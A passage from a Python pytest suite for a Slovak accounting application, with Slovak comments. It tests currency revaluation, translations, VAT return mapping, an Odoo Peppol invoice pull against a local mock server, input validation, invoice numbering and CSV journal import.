    C.delete(V + f"/entries/{pay['id']}")
    assert [e for e in C.get(V + "/journal").json() if e["doc_id"] == pay["doc_id"]] == []
    # prijatá faktúra 500 USD kurzom 1,00 a čiastočná úhrada 250 USD za 240 EUR: uhrádzaná polovica je ocenená 250, zisk 10 (321 / 663)
    C.post(V + "/entries", json={"date": "2031-05-05", "md": "518", "d": "321", "currency": "USD", "fc_amount": 500, "ref": "FP7", "text": "Služby USD"})
    p2 = C.post(V + "/entries", json={"date": "2031-06-01", "md": "321", "d": "221", "amount": 240, "currency": "USD", "fc_amount": 250, "ref": "FP7"}).json()
    rows = [(e["md"], e["d"], e["amount"]) for e in C.get(V + "/journal").json() if e["doc_id"] == p2["doc_id"]]
    assert sorted(rows) == [("321", "221", 240), ("321", "663", 10)]
    o = C.get(V + "/fx/open?date=2031-12-31").json()["rows"]
    assert [(x["account"], x["ref"], x["side"], x["open_fc"], x["open_eur"], x["rate"], x["new_eur"], x["diff"]) for x in o] == \
        [("311", "FV1", "R", 1000, 800, 1.25, 800, 0), ("321", "FP7", "P", 250, 250, 1.25, 200, -50)]
    # precenenie k 31. 12.: záväzok 250 USD klesá z 250 na 200 EUR, zisk 50 (321 / 663); druhý raz sa nezaúčtuje
    r = C.post(V + "/fx/revalue?date=2031-12-31").json()
    assert (r["rows"], r["gain"], r["loss"]) == (1, 50, 0)
    assert [(e["md"], e["d"], e["amount"], e["ref"]) for e in C.get(V + "/journal").json() if e["doc_id"] == r["doc_id"]] == [("321", "663", 50, "FP7")]
    assert C.post(V + "/fx/revalue?date=2031-12-31").status_code == 400
    assert [(x["open_eur"], x["diff"]) for x in C.get(V + "/fx/open?date=2031-12-31").json()["rows"]] == [(800, 0), (200, 0)]
    # doklad v cudzej mene: riadky sú v mene dokladu, prepočíta sa suma aj pripočítateľná položka
    from app import db, ledger
    did = ledger.create_document(cid, {"kind": "FP", "date_issue": "2031-03-10", "date_tax": "2031-03-10", "currency": "usd", "ext_number": "A55", "status": "posted"})
    ledger.post_document(cid, did, [{"md": "513", "d": "321", "amount": 100, "pp": 100, "ref": "A55", "text": "Reprezentačné USD"}], "posted", "test")
    db.commit()
    e = [x for x in C.get(V + "/journal").json() if x["doc_id"] == did][0]
    assert (e["amount"], e["pp"], e["fc_amount"], e["currency"], e["fx_rate"]) == (80, 80, 100, "USD", 1.25)


def test_language_versions():
    import importlib.util
    import pathlib
    import re
    root = pathlib.Path(__file__).resolve().parent.parent
    spec = importlib.util.spec_from_file_location("i18n_tool", root / "tools" / "i18n.py")
    tool = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(tool)
    # každý text rozhrania s diakritikou má anglický preklad a preklad má tie isté miesta {0}, {1}
    assert tool.missing() == []
    assert tool.bad_placeholders() == []
    # výslovný preklad sa volá tx(); žiadna lokálna premenná ho nesmie zatieniť (t ako parameter zhodilo obrazovku Vozidlá)
    js = (root / "app" / "static" / "app.js").read_text(encoding="utf-8")
    assert not re.search(r"(?<![\w.$])t\((?=['\"`])", js)
    assert len(re.findall(r"\b(?:const|let|var)\s+tx\b", js)) == 1 and not re.search(r"[(,\[{]\s*tx\s*(?:[,)\]}]|=>)", js)
    ui, srv = tool.dictionary(), tool.dictionary("i18n_en_srv.js")
    assert ui["Hlavná kniha"] == "General ledger" and srv["Suma riadku nesmie byť nulová"] == "The row amount must not be zero"
    assert not set(ui) & set(srv)
    # stránka načíta slovníky pred programom a má prepínač jazyka
    html = C.get("/").text
    assert html.index("i18n_en.js?v=") < html.index("i18n_en_srv.js?v=") < html.index("app.js?v=") and 'id="lang"' in html
    # hlášky servera, ktoré idú používateľovi, majú preklad (šablóna s miestami sa hľadá ako vzor)
    msg = C.post("/api/v1/c/1/entries", json={"date": "2031-01-05", "md": "501", "d": "321", "amount": 0, "other_year": True}).json()["detail"]
    assert msg in srv
    # faktúra v PDF po anglicky: popisy v angličtine, slovenská verzia bez zmeny
    from pypdf import PdfReader
    import io
    cid = C.post("/api/v1/companies", json={"name": "Jazyková s. r. o.", "ic_dph": "SK2020000000", "vat_payer": 1, "year": 2031, "iban": "SK3112000000198742637541"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    pid = C.post(V + "/partners", json={"name": "Customer GmbH", "country": "AT", "ic_dph": "ATU12345678"}).json()["id"]
    d = C.post(V + "/invoices", json={"kind": "FV", "partner_id": pid, "date_issue": "2031-02-01", "date_tax": "2031-02-01",
                                      "lines": [{"text": "Consulting", "qty": 2, "unit": "hod", "price": 100, "vat_code": "VEUS", "account": "602"}]}).json()
    en = PdfReader(io.BytesIO(C.get(V + f"/documents/{d['id']}/invoice.pdf?lang=en").content)).pages[0].extract_text()
    sk = PdfReader(io.BytesIO(C.get(V + f"/documents/{d['id']}/invoice.pdf").content)).pages[0].extract_text()
    assert "Invoice no." in en and "Customer" in en and "Due date" in en and "Reverse charge (prenesenie daňovej povinnosti)" in en and "Odberateľ" not in en
    assert "Faktúra č." in sk and "Odberateľ" in sk and "Dátum splatnosti" in sk and "Reverse charge" not in sk


def test_vat_codes_verified_and_records_under_section_70():
    from app import db
    # všetky kódy z programu sú overené voči poučeniu k tlačivu od 1. 7. 2025 a mapovanie sa pri štarte prepíše stavom z programu
    codes = {c["code"]: c for c in db.q("SELECT * FROM vat_codes")}
    assert all(c["verified"] for c in codes.values())
    assert (codes["VEUT"]["base_row"], codes["VEX"]["base_row"], codes["VOSL"]["base_row"], codes["VEUS"]["base_row"]) == ("r13,r14", "r13,r15", "r13", None)
    assert (codes["NPDP23"]["base_row"], codes["NPDP23"]["tax_row"], codes["NPDP23"]["ded_row"]) == ("r09b", "r10b", "r19")
    assert (codes["NDOV23"]["ded_row"], codes["NDOV23"]["ded_sub_row"]) == ("r19", "r23")
    cid = C.post("/api/v1/companies", json={"name": "Záznamová s. r. o.", "ic_dph": "SK2020000001", "vat_payer": 1, "year": 2032}).json()["id"]
    V = f"/api/v1/c/{cid}"
    eu = C.post(V + "/partners", json={"name": "Kunde GmbH", "country": "DE", "ic_dph": "DE123456789"}).json()["id"]
    sk = C.post(V + "/partners", json={"name": "Dodávateľ, s. r. o.", "country": "SK", "ic_dph": "SK2020000002"}).json()["id"]

    def post(doc, md, d, amount, code, part, partner=None, kind="ID", **kw):
        return C.post(V + "/entries", json={"date": "2032-03-10", "doc_number": doc, "kind": kind, "md": md, "d": d, "amount": amount, "vat_code": code,
                                            "vat_part": part, "partner_id": partner, "text": doc, **kw}).json()
    post("F1", "311", "604", 1000, "VEUT", "Z", eu)             # dodanie tovaru do IČŠ: r. 13 a 14
    post("F2", "311", "604", 2000, "VEX", "Z")                   # vývoz: r. 13 a 15
    post("F3", "311", "602", 300, "VOSL", "Z", sk)               # oslobodené § 28 až 42: len r. 13
    post("F4", "311", "602", 500, "VEUS", "Z", eu)               # služba do IČŠ: do priznania nejde, len SV
    post("F5", "311", "602", 400, "VPDP", "Z", sk)               # tuzemský prenos, dodávateľ: do priznania nejde, len KV A.2
    d = post("P1", "518", "321", 1000, "NPDP23", "Z", sk)["doc_id"]             # prenos, príjemca: r. 09b, 10b, 19
    post("P1", "343", "343", 230, "NPDP23", "D", sk, doc_id=d)
    d = post("P2", "131", "321", 800, "NDOV23", "Z")["doc_id"]                  # dovoz: r. 19 a 23
    post("P2", "343", "379", 184, "NDOV23", "D", doc_id=d)
    d = post("P3", "518", "321", 100, "N23", "Z", sk)["doc_id"]                 # tuzemský nákup: r. 19 a 21
    post("P3", "343", "321", 23, "N23", "D", sk, doc_id=d)
    v = C.get(V + "/vat/2032-03").json()["dph"]
    R = v["rows"]
    assert (R["r13"], R["r14"], R["r15"], R["r16"]) == (3300, 1000, 2000, 0)
    assert (R["r09b"], R["r10b"], R["r11b"], R["r12b"], R["r17"]) == (1000, 230, 0, 0, 230)
    assert (R["r19"], R["r21"], R["r22"], R["r23"], R["r33"]) == (437, 23, 0, 184, 207)
    assert v["warnings"] == []
    rec = C.get(V + "/vat/2032-03/records").json()
    S = {s["key"]: s for s in rec["sections"]}
    assert rec["agrees"] and (rec["tax_records"], rec["ded_records"]) == (230, 437)
    assert [(r["inv"], r["code"], r["z"], r["rows"]) for r in S["B"]["rows"]] == [("F1", "VEUT", 1000, "13, 14, SV 0"), ("F4", "VEUS", 500, "SV 2")]
    assert [(r["code"], r["rows"]) for r in S["C"]["rows"]] == [("VEX", "13, 15")]
    assert sorted((r["code"], r["rows"], r["kv"]) for r in S["A"]["rows"]) == [("VOSL", "13", ""), ("VPDP", "", "A2")]
    assert [(r["code"], r["z"], r["d"], r["o"], r["rows"], r["kv"]) for r in S["E"]["rows"]] == [("NPDP23", 1000, 230, 230, "09b, 10b, 19", "B1")]
    assert [(r["code"], r["o"], r["rows"]) for r in S["F"]["rows"]] == [("NDOV23", 184, "19, 23")]
    assert [(r["code"], r["partner"], r["ic_dph"], r["o"]) for r in S["G"]["rows"]] == [("N23", "Dodávateľ, s. r. o.", "SK2020000002", 23)]
    from pypdf import PdfReader
    import io
    pdf = PdfReader(io.BytesIO(C.get(V + "/vat/2032-03/records.pdf").content))
    text = "\n".join(p.extract_text() for p in pdf.pages)
    assert "Záznamy podľa § 70 zákona o DPH za marec 2032" in text and "Dovoz tovaru" in text and "Záznamy súhlasia s priznaním." in text
    assert "Rekapitulácia na riadky daňového priznania" in text and "§ 70 ods. 11" in text
    assert "záznamy DPH" in C.get(V + "/vat/2032-03").json()["mail"]["body"]


def test_odoo_peppol_pull():
    """Odoo ako prístupový bod Peppol: spojenie cez JSON-2 API, výber firmy podľa DIČ, prevzatie doručených XML do schránky."""
    import base64, threading
    from http.server import BaseHTTPRequestHandler, HTTPServer
    xml = (ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes()
    tdd = b'<?xml version="1.0"?><TaxData xmlns="urn:oasis:names:specification:ubl:schema:xsd:TaxData-1"/>'
    state = {"moves": [{"id": 11, "name": "BILL/2031/0001", "ref": "FA-1", "move_type": "in_invoice", "peppol_message_uuid": "uuid-1",
                        "peppol_move_state": "done", "invoice_date": "2031-03-01", "amount_total": 1574.4, "state": "draft"},
                       {"id": 12, "name": "BILL/2031/0002", "ref": "FA-2", "move_type": "in_invoice", "peppol_message_uuid": "uuid-2",
                        "peppol_move_state": "done", "invoice_date": "2031-03-02", "amount_total": 10, "state": "draft"}],
             "calls": []}

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_POST(self):
            body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
            state["calls"].append((self.path, self.headers.get("X-Odoo-Database"), body))
            if self.headers.get("Authorization") != "bearer tajny-kluc":
                return self._send(401, {"name": "werkzeug.exceptions.Unauthorized", "message": "Invalid apikey"})
            if not self.path.startswith("/json/2/"):
                return self._send(404, {"message": "not found"})
            model, method = self.path.split("/")[3:5]
            if (model, method) == ("res.company", "search_read"):
                return self._send(200, [{"id": 1, "name": "Iná firma s. r. o.", "vat": "SK2020111111", "peppol_eas": "0245", "peppol_endpoint": "2020111111", "account_peppol_proxy_state": "sender"},
                                        {"id": 2, "name": "Odoo príjemca s. r. o.", "vat": False, "peppol_eas": "0245", "peppol_endpoint": "2099123499", "account_peppol_proxy_state": state.get("peppol", "receiver")}])
            if (model, method) == ("account.move", "search_read"):
                assert ["company_id", "=", 2] in body["domain"] and body["context"] == {"allowed_company_ids": [2]}
                return self._send(200, state["moves"])
            if (model, method) == ("ir.attachment", "search_read"):
                ids = [d for d in body["domain"] if d[0] == "res_id"][0][2]
                rows = [{"id": 1, "res_id": 11, "name": "TDD_faktura.xml", "datas": base64.b64encode(tdd).decode()},
                        {"id": 2, "res_id": 11, "name": "faktura FA-1.xml", "datas": base64.b64encode(xml).decode()}]
                return self._send(200, [r for r in rows if r["res_id"] in ids])
            self._send(404, {"message": "unknown"})

        def _send(self, code, obj):
            data = json.dumps(obj).encode()
            self.send_response(code); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(data)))
            self.end_headers(); self.wfile.write(data)

    srv = HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{srv.server_port}"
    try:
        cid = C.post("/api/v1/companies", json={"name": "Príjemca s. r. o.", "dic": "2099123499", "ic_dph": "SK2099123499", "vat_payer": 1, "year": 2031}).json()["id"]
        V = f"/api/v1/c/{cid}"
        assert C.get(V + "/odoo").json() == {"configured": False}
        assert C.post(V + "/odoo/pull").status_code == 400
        assert C.put(V + "/odoo", json={"url": "localhost:8069", "db": "sk", "api_key": "x"}).status_code == 400
        # zlý kľúč: údaje sa uložia, Odoo ho odmietne a hláška má preklad
        r = C.put(V + "/odoo", json={"url": url + "/", "db": "sk", "api_key": "zly"})
        assert r.status_code == 502 and "odmietlo API kľúč" in r.json()["detail"]
        from app import db as _db
        import importlib.util
        spec = importlib.util.spec_from_file_location("i18n_tool2", ROOT / "tools" / "i18n.py")
        tool = importlib.util.module_from_spec(spec); spec.loader.exec_module(tool)
        assert r.json()["detail"] in tool.dictionary("i18n_en_srv.js")
        # správny kľúč: firma sa nájde podľa DIČ, kľúč sa von nevracia
        r = C.put(V + "/odoo", json={"url": url, "db": "sk", "api_key": "tajny-kluc"}).json()
        assert r["matched"] and r["odoo_company_id"] == 2 and r["odoo_company"] == "Odoo príjemca s. r. o." and r["peppol_state"] == "receiver"
        assert r["has_key"] and "tajny-kluc" not in json.dumps(r) and "api_key" not in r
        assert state["calls"][-1][0] == "/json/2/res.company/search_read" and state["calls"][-1][1] == "sk"
        assert "tajny-kluc" not in C.get("/api/v1/companies").text and "tajny-kluc" not in C.get(V + "/odoo").text
        # prázdny kľúč pri ďalšom uložení ponechá pôvodný
        assert C.put(V + "/odoo", json={"url": url, "db": "sk", "api_key": ""}).json()["matched"]
        # prevzatie: faktúra s XML ide do schránky s návrhom, TDD sa preskočí, faktúra bez XML sa ohlási a skúsi nabudúce
        r = C.post(V + "/odoo/pull").json()
        assert r["in_odoo"] == 2 and r["already"] == 0 and len(r["imported"]) == 1 and r["no_xml"] == ["FA-2"]
        d = C.get(V + f"/documents/{r['imported'][0]['id']}").json()
        assert d["kind"] == "FP" and d["source"] == "peppol" and d["status"] == "proposed" and d["partner"].startswith("Vzorový prenajímateľ")
        assert d["entries"] and all(e["status"] == "draft" for e in d["entries"]) and d["file_name"] == "faktura FA-1.xml"
        assert C.get(V + f"/documents/{d['id']}/file").content == xml
        # druhé prevzatie nič nezdvojí, ani po zmazaní dokladu v programe
        r2 = C.post(V + "/odoo/pull").json()
        assert r2["imported"] == [] and r2["already"] == 1 and r2["no_xml"] == ["FA-2"] and r2["can_receive"] and r2["peppol_state"] == "receiver"
        # firma v Odoo ešte nie je registrovaná na príjem: prevzatie to povie a stav v prepojení sa aktualizuje
        state["peppol"] = "smp_registration"
        r3 = C.post(V + "/odoo/pull").json()
        assert not r3["can_receive"] and r3["peppol_state"] == "smp_registration" and r3["peppol_state_text"] == "registrácia na príjem prebieha"
        assert C.get(V + "/odoo").json()["peppol_state"] == "smp_registration"
        state["peppol"] = "receiver"
        assert C.delete(V + f"/documents/{d['id']}").status_code == 200
        assert C.post(V + "/odoo/pull").json()["imported"] == []
        assert C.get(V + "/odoo").json()["last_pull"]
        # nedostupné Odoo a zrušenie prepojenia
        srv.shutdown(); srv.server_close()
        r = C.post(V + "/odoo/pull")
        assert r.status_code == 502 and "nedostupné" in r.json()["detail"]
        assert C.delete(V + "/odoo").json() == {"ok": True} and C.get(V + "/odoo").json() == {"configured": False}
    finally:
        try:
            srv.shutdown(); srv.server_close()
        except Exception:
            pass


def test_input_guards_amount_vat_code_and_year():
    """vstup, ktorý sa nedá jednoznačne prečítať, sa odmietne - nesmie sa potichu zapísať inak."""
    import pytest
    from app import ledger
    for s, v in [("1.234,50", 1234.5), ("1,234.50", 1234.5), ("1 234,50", 1234.5), ("1 234,50", 1234.5), ("1234,5", 1234.5),
                 ("1.234.567", 1234567), ("1,234,567.89", 1234567.89), ("-12,30", -12.3), ("0,125", 0.125), (".5", 0.5), (12.5, 12.5)]:
        assert ledger.to_num(s) == v, s
    for bad in ("1.23.4", "12a", "1.234,5.6", "12,34.56", "-", "1'2'3,4,5"):
        with pytest.raises(ValueError):
            ledger.to_num(bad)
    cid = C.post("/api/v1/companies", json={"name": "Vstupy s. r. o.", "ic_dph": "SK2020000001", "vat_payer": 1, "year": 2031}).json()["id"]
    V = f"/api/v1/c/{cid}"
    # suma ako text s oddeľovačom tisícov sa prečíta celá (predtým 1,23)
    e = C.post(V + "/entries", json={"date": "2031-02-03", "md": "501", "d": "221", "amount": "1.234,50"}).json()
    assert e["amount"] == 1234.5
    assert C.patch(V + f"/entries/{e['id']}", json={"amount": "2 000,10"}).json()["amount"] == 2000.1
    assert C.post(V + "/entries", json={"date": "2031-02-03", "md": "501", "d": "221", "amount": "1.23.4"}).status_code == 400
    # neznámy kód DPH: riadok denníka, úprava riadka aj rýchla faktúra sa odmietnu a nenechajú po sebe prázdny doklad
    docs = len(C.get(V + "/documents?status=").json())
    r = C.post(V + "/entries", json={"date": "2031-02-03", "md": "501", "d": "321", "amount": 10, "vat_code": "XX9"})
    assert r.status_code == 400 and "XX9" in r.json()["detail"]
    assert C.patch(V + f"/entries/{e['id']}", json={"vat_code": "XX9"}).status_code == 400
    assert C.patch(V + f"/entries/{e['id']}", json={"vat_code": "n23", "vat_part": "Z"}).json()["vat_code"] == "N23"
    q = {"kind": "FP", "partner": "Dodávateľ kódov", "ext_number": "K1", "date_issue": "2031-02-04", "post": True}
    r = C.post(V + "/documents", json={**q, "lines": [{"account": "518", "base": 100, "vat_code": "XX9"}]})
    assert r.status_code == 400 and "XX9" in r.json()["detail"]
    r = C.post(V + "/documents", json={**q, "lines": [{"account": "518", "base": 100, "vat_code": "V23"}]})
    assert r.status_code == 400 and "V23" in r.json()["detail"]
    r = C.post(V + "/documents", json={**q, "kind": "ZP", "lines": [{"account": "518", "base": 100, "vat_code": "XX9"}]})
    assert r.status_code == 400
    assert len(C.get(V + "/documents?status=").json()) == docs
    d = C.post(V + "/documents", json={**q, "lines": [{"account": "518", "base": "1.000,00", "vat_code": "n23"}]}).json()
    assert sorted((x["vat_code"], x["amount"]) for x in d["entries"]) == [("N23", 230.0), ("N23", 1000.0)]
    # preklep v roku: 2062 pri účtovnom roku 2031 sa nezapíše bez potvrdenia, rok pred a po áno
    r = C.post(V + "/entries", json={"date": "2062-12-05", "md": "501", "d": "221", "amount": 5})
    assert r.status_code == 400 and "2031" in r.json()["detail"]
    assert C.patch(V + f"/entries/{e['id']}", json={"date": "2062-02-03"}).status_code == 400
    assert C.post(V + "/documents", json={**q, "date_issue": "2062-02-04", "lines": [{"account": "518", "base": 1, "vat_code": "N23"}]}).status_code == 400
    assert C.post(V + "/invoices", json={"kind": "FV", "partner": "Odberateľ", "date_issue": "2062-02-04", "lines": [{"text": "x", "price": 1, "vat_code": "V23"}]}).status_code == 400
    assert C.post(V + "/entries", json={"date": "2032-01-05", "md": "501", "d": "221", "amount": 5}).status_code == 200
    ok = C.post(V + "/entries", json={"date": "2062-12-05", "md": "501", "d": "221", "amount": 5, "other_year": True})
    assert ok.status_code == 200 and ok.json()["doc_number"] == "ID2062-0001"
    # hlášky majú anglický preklad (šablóny s miestami)
    import re as _re
    srvd = json.loads(_re.search(r"=\s*(\{.*\})\s*;", (ROOT / "app/static/i18n_en_srv.js").read_text(encoding="utf8"), _re.S).group(1))
    for k in ("Neplatné číslo: {0}", "Neznámy kód DPH: {0} (zoznam kódov je v Nastaveniach a v našepkávači poľa DPH)",
              "Dátum {0} je ďaleko od účtovného roka {1} (preklep?) - zapíše sa len s potvrdením"):
        assert k in srvd


def test_bulk_post_with_empty_selection_posts_nothing():
    """prázdny zoznam vybraných dokladov nesmie schváliť všetky návrhy."""
    from app import ledger
    assert ledger.bulk_post(CID, []) == {"posted": [], "skipped": []}


def test_invoice_number_assigned_at_issue():
    """návrh vystavenej faktúry neberie číslo z radu - zmazaný návrh nenechá dieru."""
    cid = C.post("/api/v1/companies", json={"name": "Rad faktúr s. r. o.", "ic_dph": "SK2020000002", "vat_payer": 1, "year": 2031}).json()["id"]
    V = f"/api/v1/c/{cid}"
    pid = C.post(V + "/partners", json={"name": "Odberateľ radu", "ico": "12345678"}).json()["id"]
    inv = lambda post, day="2031-03-01": C.post(V + "/invoices", json={"kind": "FV", "partner_id": pid, "date_issue": day, "post": post,
                                                                       "lines": [{"text": "Služba", "price": 100, "vat_code": "V23"}]}).json()
    d1 = inv(False)
    assert d1["number"].startswith("NFV") and d1["status"] == "proposed" and not d1["vs"]
    f1 = inv(True)
    assert f1["number"] == "FV2031-0001" and f1["ext_number"] == f1["vs"] == "20310001"
    d2 = inv(False)
    assert C.delete(V + f"/documents/{d1['id']}").status_code == 200
    # návrh schválený v Doklady dostane ďalšie číslo z radu a riadky nesú skutočné číslo faktúry ako VS
    p2 = C.post(V + f"/documents/{d2['id']}/post").json()
    assert p2["status"] == "posted" and p2["number"] == "FV2031-0002" and p2["vs"] == "20310002"
    assert {e["ref"] for e in p2["entries"]} == {"20310002"} and all(e["status"] == "posted" for e in p2["entries"])
    assert all("NFV" not in (e["text"] or "") for e in p2["entries"])
    # úprava návrhu s vystavením vo formulári faktúry
    d3 = inv(False)
    f3 = C.put(V + f"/invoices/{d3['id']}", json={"kind": "FV", "partner_id": pid, "date_issue": "2031-03-02", "post": True,
                                                   "lines": [{"text": "Služba", "price": 50, "vat_code": "V23"}]}).json()
    assert f3["number"] == "FV2031-0003" and f3["total"] == 61.5


def test_class7_balance_named_and_depreciation_row_not_deletable():
    """Počiatočný stav proti 701 bez druhej strany: súvaha nesedí a výkaz povie prečo. Riadok odpisu z evidencie majetku sa nedá
    zmazať samostatne - evidencia by ho ďalej mala ako zaúčtovaný."""
    cid = C.post("/api/v1/companies", json={"name": "Trieda 7 s. r. o.", "vat_payer": 0, "year": 2041}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda date, md, d, amount, **k: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "text": "t", **k}).json()
    ent("2041-01-01", "221", "701", 5000, kind="PS"); ent("2041-01-01", "701", "411", 5000, kind="PS")
    assert not C.get(V + "/reports/statements").json().get("warnings")
    ent("2041-01-01", "022", "413", 12000); ent("2041-01-01", "701", "082", 1750)      # auto mimo 701, oprávky cez 701
    for form in ("MUJ", "POD"):
        uz = C.get(V + f"/reports/statements?form={form}").json()
        assert any("701 MD 1750.00" in w for w in uz["warnings"]), uz["warnings"]
    assert C.get(V + "/reports/statements").json()["diff"] == -1750
    a = C.post(V + "/assets", json={"name": "Auto", "account": "022", "date_in": "2041-01-10", "cost": 12000, "acc_months": 48}).json()
    assert C.post(V + "/assets/post-due", json={"upto": "2041-02-28"}).json()["documents"] == 2
    row = next(e for e in C.get(V + "/journal").json() if e["md"] == "551")
    r = C.delete(V + f"/entries/{row['id']}")
    assert r.status_code == 400 and row["doc_number"] in r.json()["detail"]
    # celý doklad odpisov sa zmazať dá a odpis sa vráti medzi nezaúčtované
    assert C.post(V + f"/documents/{row['doc_id']}/unpost").status_code == 200 and C.delete(V + f"/documents/{row['doc_id']}").status_code == 200
    card = C.get(V + f"/assets/{a['asset']['id']}").json()
    assert sum(1 for i in card["items"] if i["doc_id"]) == 1


def test_journal_document_kinds_and_own_numbers():
    """druh dokladu z denníka (PS, PD, BV, MZ), viac riadkov pod jedným vlastným číslom, počiatočné stavy nie sú obrat."""
    cid = C.post("/api/v1/companies", json={"name": "Druhy dokladov s. r. o.", "vat_payer": 0, "year": 2042}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda doc, md, d, amount, date="2042-01-01": C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "doc_number": doc})
    a = ent("PS", "221", "701", 8000).json()                      # len druh v poli Doklad = nový doklad toho druhu
    assert a["doc_number"] == "PS2042-0001" and a["doc_kind"] == "PS"
    assert ent(a["doc_number"], "701", "411", 8000).json()["doc_id"] == a["doc_id"]
    tb = {r["account"]: r for r in C.get(V + "/reports/trial-balance?date_from=2042-01-01&date_to=2042-12-31").json()["rows"]}
    assert tb["221"]["ps"] == 8000 and tb["221"]["md"] == 0 and tb["411"]["ps"] == -8000
    p1 = ent("VPD 15", "501", "211", 12, "2042-02-03").json()     # vlastné číslo: prvý raz nový doklad, druhý raz ten istý
    p2 = ent("VPD 15", "518", "211", 30, "2042-02-03").json()
    assert p1["doc_id"] == p2["doc_id"] and p1["doc_kind"] == "ID" and p1["ext_number"] == "VPD 15"
    assert ent("pd", "211", "221", 100, "2042-02-01").json()["doc_number"] == "PPD2042-0001"       # príjem do pokladne: rad PPD
    assert ent("VPD", "501", "211", 7, "2042-02-02").json()["doc_number"] == "VPD2042-0001"
    assert ent("PD", "501", "321", 7, "2042-02-02").json()["doc_number"] == "PD2042-0001"          # bez účtu 211 smer nie je známy
    assert ent("MZ2042/01", "521", "331", 900, "2042-01-31").json()["doc_kind"] == "MZ"      # číslo začína druhom dokladu
    assert ent("", "501", "321", 5, "2042-03-01").json()["doc_kind"] == "ID"
    r = C.post(V + "/entries", json={"date": "2042-03-01", "md": "501", "d": "321", "amount": 5, "kind": "XX"})
    assert r.status_code == 400 and "XX" in r.json()["detail"]


def test_journal_csv_import_open_items_dry_run_and_repeat():
    """import nesie partnera, VS, splatnosť a druh dokladu; kontrola nanečisto nič nezapíše; chyby majú číslo riadka;
    ten istý súbor sa druhýkrát nenačíta; uzávierkové riadky 702/710 sa vynechajú."""
    cid = C.post("/api/v1/companies", json={"name": "Prevzatie s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000010", "year": 2043}).json()["id"]
    V = f"/api/v1/c/{cid}"
    head = "poradie;datum;doklad;popis;suma;md;dal;druh;cislo;partner;ico;vs;splatnost;kod_dph\n"
    good = head + "\n".join([
        "1;01.01.2043;PS;Banka;10 000,00;221;701;;;;;;;",
        "2;01.01.2043;PS;Základné imanie;5000;701;411;;;;;;;",
        "3;01.01.2043;FV2042-0101;Pohľadávka Alfa;1.230,00;311;701;PS;20420101;Alfa s. r. o.;11111111;20420101;15.01.2043;",
        "4;01.01.2043;FP-77;Záväzok Gama;2000;701;321;PS;F77;Gama;33333333;77;31.01.2043;",
        "5;31.12.2042;UZ;Uzavretie;500;702;221;;;;;;;",
        "6;01.01.2043;PS;Nerozdelený zisk;4230;701;428;;;;;;;",
        "7;05.01.2043;FP1;Nájom;100;518;321;FP;N1;Gama;33333333;9001;20.01.2043;N23",
        "8;05.01.2043;FP1;DPH;23;343;321;FP;N1;Gama;33333333;9001;20.01.2043;N23"]) + "\n"
    bad = good + "9;xx;PS;zle;5;221;701;;;;;;;\n10;02.01.2043;X;zlý účet;5;999;701;;;;;;;\n11;02.01.2043;X;kód;5;518;321;;;;;;;XX9\n"
    docs = lambda: len(C.get(V + "/documents?status=").json())
    r = C.post(V + "/import/journal-csv?dry=1", content=bad.encode()).json()
    assert r["error_count"] == 3 and r["errors"][0].startswith("riadok 10:") and "999" in r["errors"][1] and "XX9" in r["errors"][2] and docs() == 0
    r = C.post(V + "/import/journal-csv", content=bad.encode())
    assert r.status_code == 400 and "riadok 10" in r.json()["detail"] and docs() == 0
    r = C.post(V + "/import/journal-csv?dry=1&filename=ps.csv", content=good.encode()).json()
    assert r["rows"] == 7 and r["documents"] == 4 and r["skipped_closing"] == 1 and r["kinds"] == {"PS": 3, "FP": 1} and r["balance_701"] == 0
    assert r["new_partner_count"] == 2 and r["saldo"] == {"items": 4, "no_partner": 0, "no_vs": 0, "no_due": 0} and docs() == 0
    assert not C.get(V + "/lookups").json()["partners"]                      # kontrola nanečisto nezaložila ani partnerov
    r = C.post(V + "/import/journal-csv?filename=ps.csv", content=good.encode()).json()
    assert r["entries"] == 7 and docs() == 4
    again = C.post(V + "/import/journal-csv?filename=ps.csv", content=good.encode())
    assert again.status_code == 400 and "už bol naimportovaný" in again.json()["detail"] and docs() == 4
    assert C.post(V + "/import/journal-csv?dry=1", content=good.encode()).json()["already"]
    # saldokonto: každá položka má partnera, VS, splatnosť a svoj doklad; počiatočné stavy nie sú obrat
    oi = {o["ref"]: o for o in C.get(V + "/reports/open-items").json()}
    assert oi["20420101"]["partner"] == "Alfa s. r. o." and oi["20420101"]["date_due"] == "2043-01-15" and oi["20420101"]["balance"] == 1230
    assert oi["77"]["balance"] == -2000 and oi["9001"]["balance"] == -123 and oi["9001"]["date_due"] == "2043-01-20"
    tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance?date_from=2043-01-01&date_to=2043-12-31").json()["rows"]}
    assert tb["311"]["ps"] == 1230 and tb["311"]["md"] == 0 and tb["321"]["ps"] == -2000 and tb["321"]["d"] == 123
    assert C.get(V + "/vat/2043-01").json()["dph"]["deduction"] == 23
    # úhrada z banky sa spáruje s prevzatou pohľadávkou
    e = C.post(V + "/entries", json={"date": "2043-01-10", "md": "221", "d": "311", "amount": 1230, "ref": "20420101", "partner": "Alfa s. r. o.", "kind": "BV"})
    assert e.status_code == 200 and "20420101" not in {o["ref"] for o in C.get(V + "/reports/open-items").json()}
    # neúplné počiatočné stavy: správa upozorní na 701
    r = C.post(V + "/import/journal-csv?dry=1", content=(head + "1;01.01.2043;PS;Auto;12000;022;701;;;;;;;\n").encode()).json()
    assert r["balance_701"] == -12000 and any("701" in w for w in r["warnings"])


def test_bank_accounts_statement_balances_and_file():
    """výpis ide na účet 221.x podľa IBAN-u, neznámy IBAN sa odmietne, stavy výpisu sa porovnajú s účtom, súbor sa uchová."""
    cid = C.post("/api/v1/companies", json={"name": "Dve banky s. r. o.", "vat_payer": 0, "year": 2026, "iban": "SK2111000000002900009999"}).json()["id"]
    V = f"/api/v1/c/{cid}"
